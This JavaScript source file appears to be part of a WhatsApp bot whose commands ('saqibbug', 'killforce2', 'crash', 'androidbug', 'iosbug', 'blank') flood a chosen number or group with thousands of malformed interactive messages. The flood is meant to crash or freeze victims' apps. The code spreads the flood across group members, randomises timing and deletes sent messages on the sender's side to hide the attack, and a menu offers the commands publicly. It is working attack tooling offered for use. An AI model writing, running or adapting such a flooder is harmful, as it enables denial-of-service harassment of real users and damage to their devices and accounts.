            delete require.cache[require.resolve(SAFEBUG_PAYLOAD_PATH)];
            safebugInteractive = require(SAFEBUG_PAYLOAD_PATH)?.message?.interactiveMessage || null;
        } catch (_) {}
    }

    let normalizedUserJid;
    try {
        const rawOwnJid = String(targetJid).endsWith('@lid') && sock.user?.lid ? sock.user.lid : sock.user?.id;
        normalizedUserJid = rawOwnJid ? jidNormalizedUser(rawOwnJid) : undefined;
    } catch (_) {
        normalizedUserJid = sock.user?.id || undefined;
    }

    await sock.sendMessage(from, { react: { text: reactEmoji, key: msg.key } }).catch(() => {});

    if (count > 10 || deliveryMode !== 'viewonce') {
        const batchLabel = batchMixupAll
            ? '1x ALL bug mixup + '
            : (batchProductInsert ? '1x mr saqib + 1x product + ' : '');
        const emojiNote = deliveryMode === 'ultra' ? 'har 25 par emoji call, ' : '';
        const batchNote = batchSize > 0
            ? ` (${emojiNote}har ${batchSize} par ${batchLabel}${formatDelayRange()} delay)`
            : '';
        await sock.sendMessage(from, {
            text: `⏳ *${label} Started* [${deliveryMode}]\n🎯 *Target:* \`${targetJid}\`\n📦 *Rounds:* ${count}x${batchNote}`
        }, { quoted: msg }).catch(() => {});
    }

    const trackedFloodIds = [];
    const sentMsgIds = new Set();
    let ackErrorCount = 0;
    let ackOkCount = 0;
    let lastAckError = '';
    let pendingAckCooldownMs = 0;

    const onAckUpdate = (updates) => {
        if (!Array.isArray(updates)) return;
        for (const u of updates) {
            const id = u?.key?.id;
            if (!id || !sentMsgIds.has(id)) continue;
            const st = u?.update?.status;
            if (st === 0) {
                ackErrorCount++;
                const code = Array.isArray(u?.update?.messageStubParameters) ? u.update.messageStubParameters[0] : '';
                if (code) lastAckError = String(code);
                pendingAckCooldownMs = Math.max(pendingAckCooldownMs, 2200);
                sentMsgIds.delete(id);
            } else if (typeof st === 'number' && st >= 2) {
                ackOkCount++;
                sentMsgIds.delete(id);
            }
        }
    };
    if (typeof sock?.ev?.on === 'function') {
        sock.ev.on('messages.update', onAckUpdate);
    }

    const deleteQueue = (!skipDeleteForMe && typeof sock?.chatModify === 'function')
        ? createSequentialDeleteForMeQueue(sock, targetJid, { delayMs: 250, maxQueue: 2600 })
        : null;
    if (deleteQueue && count > 10) {
        deleteQueue.pause();
    }
    let sentCount = 0;
    let failCount = 0;
    let consecutiveFails = 0;
    let lastError = '';

    const sendOneEnvelope = async (envelope) => {
        if (!isSocketOpen(sock)) {
            throw new Error('Socket connection closed');
        }
        await waitForSocketBackpressure(sock, 256 * 1024);

        const richMessage = generateWAMessageFromContent(targetJid, envelope.msgToRelay, {
            userJid: normalizedUserJid,
            ...(envelope.allowQuoted && targetJid === from && msg?.message ? { quoted: msg } : {})
        });

        if (richMessage?.key?.id) {
            sentMsgIds.add(richMessage.key.id);
            if (sentMsgIds.size > 3000) {
                const firstId = sentMsgIds.values().next().value;
                if (firstId) sentMsgIds.delete(firstId);
            }
            if (richMessage.message) {
                trackAndPruneFloodLog(
                    trackedFloodIds,
                    richMessage.key.id,
                    count > 10 ? null : richMessage.message,
                    targetJid,
                    count > 10 ? 2 : 20
                );
            }
        }

        const relayOpts = {
            messageId: richMessage.key.id,
            ...(Array.isArray(envelope.additionalNodes) && envelope.additionalNodes.length > 0
                ? { additionalNodes: envelope.additionalNodes }
                : {}),
            ...(envelope.useDirectParticipant && String(targetJid).endsWith('@s.whatsapp.net')
                ? { participant: { jid: targetJid, count: 0 } }
                : {})
        };

        await Promise.race([
            sock.relayMessage(targetJid, richMessage.message, relayOpts),
            new Promise((_, rej) => setTimeout(() => rej(new Error(`Relay timeout (${Math.round(relayTimeoutMs / 1000)}s)`)), relayTimeoutMs))
        ]);

        if (deleteQueue && richMessage?.key?.id) {
            deleteQueue.enqueue(richMessage.key.id, richMessage.messageTimestamp);
        }
    };

    const ultraBodyLabel = interactiveMessage?.body?.text || 'mr saqibxsalu';
    const isHardMode = deliveryMode === 'hard' || deliveryMode === 'harddirect';
    const delayHardMsg = isHardMode ? buildDelayHardOldMessage(ultraBodyLabel) : null;
    if (deliveryMode === 'harddirect' && String(targetJid).endsWith('@s.whatsapp.net') && typeof sock?.assertSessions === 'function') {
        await sock.assertSessions([targetJid]).catch(() => {});
    }
    const ultraCallInteractive = (deliveryMode === 'ultra' || deliveryMode === 'call')
        ? buildUltraCallInteractive(targetJid, sock, ultraBodyLabel, deliveryMode === 'ultra' ? 20000 : 80000)
        : null;
    const ultraOrderInteractive = (deliveryMode === 'ultra' || deliveryMode === 'order')
        ? buildUltraOrderInteractive(ultraBodyLabel, deliveryMode === 'ultra' ? 6000 : 25000)
        : null;
    const heavyCallReqInteractive = (deliveryMode === 'ultra' || deliveryMode === 'callreq')
        ? buildHeavyCallRequestInteractive(ultraBodyLabel, 300000)
        : null;
    const pureCallReqInteractive = (deliveryMode === 'ultra')
        ? buildPureCallRequestInteractive(300000)
        : null;

    let mixupResources = null;
    if (batchMixupAll && deliveryMode === 'ultra') {
        let mixupSafebug = safebugInteractive;
        if (!mixupSafebug) {
            try {
                delete require.cache[require.resolve(SAFEBUG_PAYLOAD_PATH)];
                mixupSafebug = require(SAFEBUG_PAYLOAD_PATH)?.message?.interactiveMessage || null;
            } catch (_) {}
        }
        let iosTargets = [targetJid];
        if (String(targetJid).endsWith('@g.us') && typeof sock?.groupMetadata === 'function') {
            try {
                const meta = await sock.groupMetadata(targetJid);
                const ownDigits = String(sock?.user?.id || '').split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
                const members = (meta?.participants || [])
                    .map((p) => p?.id || p?.jid)
                    .filter((jid) => {
                        if (!jid) return false;
                        const d = String(jid).split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
                        return (!ownDigits || d !== ownDigits) && !ownerManager.isOwnerNumber?.(d);
                    });
                if (members.length > 0) iosTargets = members;
            } catch (_) {}
        }
        mixupResources = {
            hardMsg: delayHardMsg || buildDelayHardOldMessage(ultraBodyLabel, 120000, 300),
            safebugInteractive: mixupSafebug,
            androidPayload: buildAndroidFcPayload(),
            iosTargets
        };
    }

    const sendAllMixupRound = async (batchIndex) => {
        const safeStep = async (stepName, fn) => {
            if (!isSocketOpen(sock)) return;
            try {
                await Promise.race([
                    fn(),
                    new Promise((_, rej) => setTimeout(() => rej(new Error(`${stepName} timeout`)), relayTimeoutMs))
                ]);
            } catch (stepErr) {
                console.error(`[${label}] Mixup(${stepName}) at ${batchIndex}/${count} failed:`, stepErr?.message || stepErr);
            }
            await sleep(randomBetween(15, 35));
        };

        if (heavyCallReqInteractive) {
            await safeStep('mr_saqib_callreq', () => sendOneEnvelope(buildRelayEnvelope(heavyCallReqInteractive, 'v3', fallbackNodes)));
        }
        if (ultraOrderInteractive) {
            await safeStep('product_order', () => sendOneEnvelope(buildRelayEnvelope(ultraOrderInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES)));
        }
        if (mixupResources?.safebugInteractive) {
            await safeStep('safebug', () => sendOneEnvelope(buildRelayEnvelope(mixupResources.safebugInteractive, 'viewonce', fallbackNodes)));
        }
        if (mixupResources?.hardMsg) {
            await safeStep('hard_delay', () => sendOneEnvelope({ msgToRelay: mixupResources.hardMsg, additionalNodes: [], allowQuoted: false }));
        }
        if (mixupResources?.androidPayload) {
            await safeStep('android_bug', async () => {
                const msgId = await sock.relayMessage(targetJid, mixupResources.androidPayload, { noSelfSync: true });
                if (typeof msgId === 'string' && msgId) {
                    trackAndPruneFloodLog(trackedFloodIds, msgId, null, targetJid, 3);
                    if (deleteQueue) deleteQueue.enqueue(msgId, Math.floor(Date.now() / 1000));
                }
            });
        }
        if (mixupResources?.iosTargets?.length) {
            await safeStep('ios_bug', () => runIosStatusBug(sock, mixupResources.iosTargets, 1));
        }
        await safeStep('crashgrup', () => crashgrup(sock, targetJid, 1));
        if (!String(targetJid).endsWith('@g.us')) {
            await safeStep('blank', () => blank(sock, targetJid));
        }
    };

    const getStepPause = (index) => {
        if (fastBurstCount > 0 && index < fastBurstCount) {
            return burstStepDelayMaxMs > burstStepDelayMs
                ? randomBetween(burstStepDelayMs, burstStepDelayMaxMs)
                : burstStepDelayMs;
        }
        if (stepDelayMaxMs > stepDelayMs) {
            return randomBetween(stepDelayMs, stepDelayMaxMs);
        }
        return stepDelayMs;
    };

    try {
        for (let i = 0; i < count; i++) {
            let hadError = false;
            try {
                if (deliveryMode === 'hard') {
                    await sendOneEnvelope({ msgToRelay: delayHardMsg, additionalNodes: [], allowQuoted: false });
                } else if (deliveryMode === 'harddirect') {
                    await sendOneEnvelope({
                        msgToRelay: delayHardMsg,
                        additionalNodes: [],
                        allowQuoted: false,
                        useDirectParticipant: true
                    });
                } else if (deliveryMode === 'ultra') {
                    await sendOneEnvelope(buildRelayEnvelope(pureCallReqInteractive, 'v3', CALL_PERMISSION_ADDITIONAL_NODES));
                } else if (deliveryMode === 'call') {
                    await sendOneEnvelope(buildRelayEnvelope(ultraCallInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES));
                } else if (deliveryMode === 'callreq') {
                    await sendOneEnvelope(buildRelayEnvelope(heavyCallReqInteractive, 'v3', fallbackNodes));
                } else if (deliveryMode === 'order') {
                    await sendOneEnvelope(buildRelayEnvelope(ultraOrderInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES));
                } else if (deliveryMode === 'combo') {
                    if (i === 0 && safebugInteractive) {
                        await sendOneEnvelope(buildRelayEnvelope(safebugInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES));
                        await new Promise(r => setTimeout(r, 200));
                    }
                    await sendOneEnvelope(buildRelayEnvelope(interactiveMessage, 'v3', fallbackNodes));
                } else {
                    await sendOneEnvelope(buildRelayEnvelope(interactiveMessage, deliveryMode, fallbackNodes));
                }

                sentCount++;
                consecutiveFails = 0;
            } catch (relayErr) {
                hadError = true;
                failCount++;
                consecutiveFails++;
                lastError = String(relayErr?.message || relayErr || 'Relay failed');
                console.error(`[${label}] Relay ${i + 1}/${count} to ${targetJid} failed:`, lastError);
                if (/connection closed|not open|logged out|stream errored/i.test(lastError) || consecutiveFails >= 15) {
                    break;
                }
                await sleep(1200);
            }

            if (pendingAckCooldownMs > 0) {
                const waitMs = pendingAckCooldownMs;
                pendingAckCooldownMs = 0;
                await sleep(waitMs);
            }

            if (i + 1 < count) {
                const inFastBurst = fastBurstCount > 0 && (i + 1) <= fastBurstCount;
                if (deliveryMode === 'ultra' && !hadError && (i + 1) % 25 === 0 && ultraCallInteractive) {
                    const callPause = getStepPause(i);
                    if (callPause > 0) await sleep(callPause);
                    try {
                        await sendOneEnvelope(buildRelayEnvelope(ultraCallInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES));
                    } catch (emojiErr) {
                        console.error(`[${label}] Emoji call insert at ${i + 1}/${count} failed:`, emojiErr?.message || emojiErr);
                    }
                }
                const isBatchBoundary = batchSize > 0 && (i + 1) % batchSize === 0;
                if (isBatchBoundary) {
                    purgeTrackedFloodLogs(trackedFloodIds);
                    if (deleteQueue) deleteQueue.resume();

                    const totalBatchDelay = batchDelayMs > 0
                        ? (batchDelayMaxMs > batchDelayMs ? randomBetween(batchDelayMs, batchDelayMaxMs) : batchDelayMs)
                        : 0;
                    const preRatio = 0.45 + Math.random() * 0.25;
                    if (totalBatchDelay > 0) {
                        const preDelay = (batchProductInsert && deliveryMode === 'ultra' && !hadError)
                            ? Math.max(Math.round(totalBatchDelay * preRatio), 200)
                            : totalBatchDelay;
                        await sleep(preDelay);
                    }
                    if ((batchMixupAll || batchProductInsert) && deliveryMode === 'ultra' && !hadError) {
                        if (batchMixupAll) {
                            await sendAllMixupRound(i + 1);
                        } else {
                            if (heavyCallReqInteractive) {
                                try {
                                    await sendOneEnvelope(buildRelayEnvelope(heavyCallReqInteractive, 'v3', fallbackNodes));
                                } catch (saqibErr) {
                                    console.error(`[${label}] Batch mr saqib call insert at ${i + 1}/${count} failed:`, saqibErr?.message || saqibErr);
                                }
                                const midPause = getStepPause(i);
                                if (midPause > 0) await sleep(midPause);
                            }
                            if (ultraOrderInteractive) {
                                try {
                                    await sendOneEnvelope(buildRelayEnvelope(ultraOrderInteractive, 'viewonce', NATIVE_FLOW_ADDITIONAL_NODES));
                                } catch (prodErr) {
                                    console.error(`[${label}] Batch product insert at ${i + 1}/${count} failed:`, prodErr?.message || prodErr);
                                }
                            }
                        }
                        if (totalBatchDelay > 0) {
                            const postDelay = Math.max(totalBatchDelay - Math.round(totalBatchDelay * preRatio), stepDelayMs);
                            await sleep(postDelay);
                        }
                    }
                    await reclaimServerMemoryIfNeeded(memoryGuard, trackedFloodIds, 240, 320, true);
                    if (deleteQueue) deleteQueue.pause();
                } else {
                    if (!inFastBurst && (i + 1) % 8 === 0) {
                        await reclaimServerMemoryIfNeeded(memoryGuard, trackedFloodIds, 240, 320, true);
                    }
                    const curHeapMb = getHeapUsedMb();
                    const curRssMb = getRssMb();
                    if (curHeapMb >= 225 || curRssMb >= 430) {
                        await reclaimServerMemoryIfNeeded(memoryGuard, trackedFloodIds, 180, 250, true);
                        await sleep(500);
                        if (typeof global.gc === 'function') {
                            try { global.gc(); } catch (_) {}
                        }
                        if (getHeapUsedMb() >= 238 || getRssMb() >= 460) {
                            lastError = `Server memory guard pause (heap=${getHeapUsedMb()}MB, rss=${getRssMb()}MB)`;
                            break;
                        }
                    }
                    const pauseMs = hadError ? Math.max(stepDelayMs, 150) : getStepPause(i);
                    if (pauseMs > 0) await sleep(pauseMs);
                }
            }
        }

        if (count > 10 && typeof sock?.ev?.on === 'function') {
            await sleep(800);
        }
        if (deleteQueue) {
            deleteQueue.resume();
            await deleteQueue.flushShort(2000);
        }
        purgeTrackedFloodLogs(trackedFloodIds);

        const ackAccepted = Math.max(0, sentCount - ackErrorCount);
        await sock.sendMessage(from, { react: { text: ackAccepted > 0 ? '✅' : '❌', key: msg.key } }).catch(() => {});
        const targetLine = targetJid !== from ? ` to \`${targetJid}\`` : '';
        const failLine = failCount > 0 ? `\n❌ *Relay Failed:* ${failCount}${lastError ? ` (${lastError})` : ''}` : '';
        const ackLine = ackErrorCount > 0
            ? `\n⚠️ *WA Rejected:* ${ackErrorCount}${lastAckError ? ` (Code ${lastAckError})` : ''} | *Accepted:* ${ackAccepted}/${count}x`
            : '';
        const summaryHeader = ackAccepted > 0
            ? `✅ *Successfully Sent (${ackAccepted}/${count}x)*${targetLine}`
            : `❌ *${label} Failed (0/${count}x)*${targetLine}`;
        await sock.sendMessage(from, { text: `${summaryHeader}${failLine}${ackLine}\n⚡ *Powered by SAQIB*` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { react: { text: '❌', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `❌ *${label} failed:* ${err.message}` }, { quoted: msg });
    } finally {
        if (isHeavyFlood && activeHeavyFloodCount > 0) {
            activeHeavyFloodCount--;
        }
        if (typeof sock?.ev?.off === 'function') {
            sock.ev.off('messages.update', onAckUpdate);
        } else if (typeof sock?.ev?.removeListener === 'function') {
            sock.ev.removeListener('messages.update', onAckUpdate);
        }
    }
}

async function safebugCommand(sock, from, msg, isOwner, args = []) {
    return await relaySavedInteractivePayload(sock, from, msg, isOwner, args, {
        payloadPath: SAFEBUG_PAYLOAD_PATH,
        label: 'Mini Bug',
        bannerTitle: 'MINI BUG (.BUG / .BUGMINI)',
        cmdExample: '.bug',
        accessNote: 'Public (Default) — .bugowner / .bugpublic se switch karein',
        reactEmoji: '🐞',
        defaultCount: 5,
        maxCount: 10,
        batchSize: 0,
        batchDelayMs: 0
    });
}

async function killforce2Command(sock, from, msg, isOwner, args = []) {
    return await relaySavedInteractivePayload(sock, from, msg, isOwner, args, {
        payloadPath: KILLFORCE2_PAYLOAD_PATH,
        label: 'Ultra Bug',
        bannerTitle: 'ULTRA BUG (.KILLFORCE2 / .SAQIBBUG)',
        cmdExample: '.saqibbug',
        accessNote: 'Public (Default) — .saqibbugowner / .killforce2owner se lock karein',
        reactEmoji: '⚡',
        defaultCount: 2000,
        maxCount: 2500,
        fastBurstCount: 25,
        burstStepDelayMs: 12,
        burstStepDelayMaxMs: 22,
        batchSize: 100,
        batchDelayMs: 1500,
        batchDelayMaxMs: 2800,
        stepDelayMs: 25,
        stepDelayMaxMs: 42,
        relayTimeoutMs: 10000,
        batchProductInsert: true,
        batchMixupAll: true,
        defaultDeliveryMode: 'ultra'
    });
}

async function toggleAccessModeCommand(sock, from, msg, isOwner, args = [], botData = null, saveBotData = null, forcedMode = null, config = {}) {
    const {
        dataKey = 'bugPublic',
        cmdName = '.bug',
        modeCmd = '.bugmode',
        publicCmd = '.bugpublic',
        ownerCmd = '.bugowner',
        bannerTitle = 'BUG ACCESS MODE',
        modeLabel = 'Bug Mode'
    } = config;

    if (!isOwner) {
        return await sock.sendMessage(from, { text: `❌ *Sirf Bot Owner hi ${cmdName} mode change kar sakta hai!*` }, { quoted: msg });
    }

    const rawArg = forcedMode || String(args[0] || '').trim().toLowerCase();
    const currentPublic = botData?.[dataKey] !== false;

    if (!rawArg || rawArg === 'status' || rawArg === 'check') {
        const statusText = currentPublic ? '🌍 PUBLIC (Default — Sab use kar sakte hain)' : '🔒 OWNER ONLY';
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 🛡️ ${toSansBold(bannerTitle)} 🛡️ 〕━━━┈⊷
┃ 📊 *Current Mode:* ${statusText}
┃
┃ 📌 *Switch Commands (Owner Only):*
┃ • *${modeCmd} public* / *${publicCmd}* — Sab ke liye ON
┃ • *${modeCmd} owner* / *${ownerCmd}* — Sirf Owner ke liye
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    let nextPublic = null;
    if (['public', 'on', 'all', 'everyone', 'open', 'true', 'enable'].includes(rawArg)) {
        nextPublic = true;
    } else if (['owner', 'owneronly', 'private', 'off', 'lock', 'false', 'disable'].includes(rawArg)) {
        nextPublic = false;
    } else {
        return await sock.sendMessage(from, {
            text: `❌ Invalid option! Use *${modeCmd} public* ya *${modeCmd} owner*`
        }, { quoted: msg });
    }

    if (botData && typeof botData === 'object') {
        botData[dataKey] = nextPublic;
        if (typeof saveBotData === 'function') saveBotData();
    }

    const replyText = nextPublic
        ? `🌍 *${modeLabel}: PUBLIC*\n\nAb sabhi users aur group members *${cmdName}* use kar sakte hain.\n_(Wapas lock karne ke liye *${ownerCmd}* ya *${modeCmd} owner* likhein)_`
        : `🔒 *${modeLabel}: OWNER ONLY*\n\nAb sirf *Bot Owner* hi *${cmdName}* use kar sakta hai.`;

    await sock.sendMessage(from, { text: replyText }, { quoted: msg });
}

async function bugmodeCommand(sock, from, msg, isOwner, args = [], botData = null, saveBotData = null, forcedMode = null) {
    return await toggleAccessModeCommand(sock, from, msg, isOwner, args, botData, saveBotData, forcedMode, {
        dataKey: 'bugPublic',
        cmdName: '.bug / .safebug',
        modeCmd: '.bugmode',
        publicCmd: '.bugpublic',
        ownerCmd: '.bugowner',
        bannerTitle: 'BUG ACCESS MODE',
        modeLabel: 'Bug Mode'
    });
}

async function crashCommand(sock, from, msg, isOwner, args = []) {
    return await relaySavedInteractivePayload(sock, from, msg, isOwner, args, {
        payloadPath: KILLFORCE2_PAYLOAD_PATH,
        label: 'Crash Hard',
        bannerTitle: 'CRASH HARD (.CRASH / .CARSH)',
        cmdExample: '.crash',
        accessNote: 'Public (Default) — .saqibbugowner / .killforce2owner se lock karein',
        reactEmoji: '💥',
        defaultCount: 100,
        maxCount: 100,
        batchSize: 10,
        batchDelayMs: 2000,
        defaultDeliveryMode: 'hard'
    });
}

async function killforce2modeCommand(sock, from, msg, isOwner, args = [], botData = null, saveBotData = null, forcedMode = null) {
    return await toggleAccessModeCommand(sock, from, msg, isOwner, args, botData, saveBotData, forcedMode, {
        dataKey: 'killforce2Public',
        cmdName: '.killforce2 / .bugsaqib / .saqibbug',
        modeCmd: '.killforce2mode',
        publicCmd: '.killforce2public',
        ownerCmd: '.killforce2owner',
        bannerTitle: 'ULTRA BUG ACCESS MODE',
        modeLabel: 'Ultra Bug Mode'
    });
}

function formatBugMenuUptime(ms) {
    const totalSec = Math.max(0, Math.floor((Number(ms) || 0) / 1000));
    const days = Math.floor(totalSec / 86400);
    const hours = Math.floor((totalSec % 86400) / 3600);
    const minutes = Math.floor((totalSec % 3600) / 60);
    const seconds = totalSec % 60;
    const parts = [];
    if (days > 0) parts.push(`${days}d`);
    if (hours > 0) parts.push(`${hours}h`);
    if (minutes > 0) parts.push(`${minutes}m`);
    parts.push(`${seconds}s`);
    return parts.join(' ');
}

function getBugMenuFallbackImage() {
    try {
        const bugPreviewPath = path.join(__dirname, '..', 'data', 'bugmenu_preview.jpg');
        if (fs.existsSync(bugPreviewPath)) return fs.readFileSync(bugPreviewPath);
        const previewPath = path.join(__dirname, '..', 'data', 'mrsaqib_preview.png');
        if (fs.existsSync(previewPath)) return fs.readFileSync(previewPath);
    } catch {}
    return null;
}

async function bugmenuCommand(sock, from, msg, botData = null, sessionManager = null, botStartTime = null) {
    await sock.sendMessage(from, { react: { text: '🛡️', key: msg.key } }).catch(() => {});

    const bugPublic = botData?.bugPublic !== false;
    const kf2Public = botData?.killforce2Public !== false;
    const bugStatus = bugPublic ? 'Public 🌍' : 'Owner Only 🔒';
    const kf2Status = kf2Public ? 'Public 🌍' : 'Owner Only 🔒';

    const profile = getEffectiveProfile(botData, sessionManager?.userId);
    const styleId = (profile.menuStyle >= 1 && profile.menuStyle <= 12) ? profile.menuStyle : 1;
    const activeStyle = STYLES[styleId] || STYLES[1];

    const userName = (msg?.pushName || 'User').replace(/[*_~`]/g, '').trim() || 'User';
    const ownerDisplay = profile.ownerName || settings.ownerName || 'SALU x MR SAQIB';
    const uptimeMs = botStartTime ? Math.max(0, Date.now() - botStartTime) : (process.uptime() * 1000);
    const now = new Date();
    const dateStr = now.toLocaleDateString('en-PK', { timeZone: 'Asia/Karachi', day: '2-digit', month: 'short', year: 'numeric' });
    const usedMem = Math.round(process.memoryUsage().rss / 1024 / 1024);
    const totalMem = Math.round(os.totalmem() / 1024 / 1024);

    const bugBoxes = [
        {
            title: 'MINI BUG (GC SAFE)',
            cmds: [
                'bug (default 5x / reply)',
                'bug <count> (1-10)',
                'bug gc <count>',
                'safebug / .bugmini',
                'bugmini <link/jid> 5'
            ]
        },
        {
            title: 'SAQIBxSALU ULTRA BUG',
            cmds: [
                'saqibbug <num>|<count>',
                'killforce2 <num>|<count>',
                'bugsaqib <num>|<count>',
                'saqibbug @user <count>',
                'saqibbug inbox <count>',
                'saqibbug <gc-link> 5'
            ]
        },
        {
            title: 'NATIVE CALL REQ & MODES',
            cmds: [
                'saqibbug callreq <num>',
                'saqibbug call <num>',
                'saqibbug order <num>',
                'saqibbug hard <num>'
            ]
        },
        {
            title: 'CRASH HARD & DEVICE BUGS',
            cmds: [
                'androidbug <num>|<count>',
                'iosbug <num>|<count>',
                'crash <num>|<count>',
                'carsh <num>|<count>',
                'crashgrup <num>|<cycles>',
                'blank <num>|<cycles>'
            ]
        },
        {
            title: 'ACCESS & OWNER SETTINGS',
            cmds: [
                'bugpublic / .bugowner',
                'bugmode',
                'saqibbugpublic / .saqibbugowner',
                'killforce2public / .killforce2owner',
                'bugmenu / .saqibbugmenu'
            ]
        }
    ];

    const totalBugCmds = bugBoxes.reduce((acc, box) => acc + box.cmds.length, 0);
    const profileData = {
        botName: 'SALUxSAQIB BUG',
        userName,
        ownerName: ownerDisplay
    };
    const statsData = {
        dateStr,
        runtimeStr: formatBugMenuUptime(uptimeMs),
        isPublic: bugPublic && kf2Public,
        usedMem,
        totalMem,
        totalCommands: totalBugCmds
    };

    const headerText = activeStyle.makeHeader(profileData, statsData);
    const liveStatusBlock =
        `╭───〔 🛡️ ${toSansBold('LIVE BUG ACCESS')} 〕───┈⊷\n` +
        `┃ 🐞 ${toSansBold('Mini Bug')}: _${bugStatus}_ (Default 5x, max 10)\n` +
        `┃ ⚡ ${toSansBold('Ultra Bug')}: _${kf2Status}_ (2000x random speed, har 100 par random delay)\n` +
        `┃ 📞 ${toSansBold('Safe Call')}: _.saqibbug callreq_ (Native Call)\n` +
        `╰━━━━━━━━━━━━━━━━━━┈⊷\n\n`;

    const bodyBoxes = bugBoxes.map(b => activeStyle.makeBox(b.title, b.cmds)).join('');
    const footerText = activeStyle.makeFooter({
        botName: 'SALUxSAQIB BUG',
        ownerName: 'SALUxSAQIB'
    });

    const menuText = `${headerText}${liveStatusBlock}${bodyBoxes}${footerText}`.trim();

    const channelContext = {
        forwardingScore: 999,
        isForwarded: true,
        forwardedNewsletterMessageInfo: {
            newsletterJid: settings.newsletterJid || '120363418542145010@newsletter',
            newsletterName: '✦ SALUxSAQIB BUG ✦',
            serverMessageId: -1
        }
    };

    let imagePayload = null;
    try {
        imagePayload = getBugMenuFallbackImage();
        if (!imagePayload && profile.menuImage && fs.existsSync(profile.menuImage)) {
            imagePayload = fs.readFileSync(profile.menuImage);
        }
        if (!imagePayload) {
            imagePayload = await getBotPic(sock);
        }
    } catch {
        imagePayload = getBugMenuFallbackImage();
    }

    if (imagePayload) {
        let timerId;
        try {
            await Promise.race([
                sock.sendMessage(from, {
                    image: imagePayload,
                    caption: menuText,
                    contextInfo: channelContext
                }, { quoted: msg }),
                new Promise((_, reject) => {
                    timerId = setTimeout(() => reject(new Error('Image menu send timeout')), 12000);
                })
            ]);
            return;
        } catch (imgErr) {
            console.warn('[bugmenuCommand] Image send failed, falling back to text:', imgErr.message);
        } finally {
            if (timerId) clearTimeout(timerId);
        }
    }

    await sock.sendMessage(from, { text: menuText, contextInfo: channelContext }, { quoted: msg });
}

module.exports = {
    crashgrupCommand,
    iosbugCommand,
    androidbugCommand,
    blankCommand,
    safebugCommand,
    bugmodeCommand,
    killforce2Command,
    crashCommand,
    killforce2modeCommand,
    bugmenuCommand
};
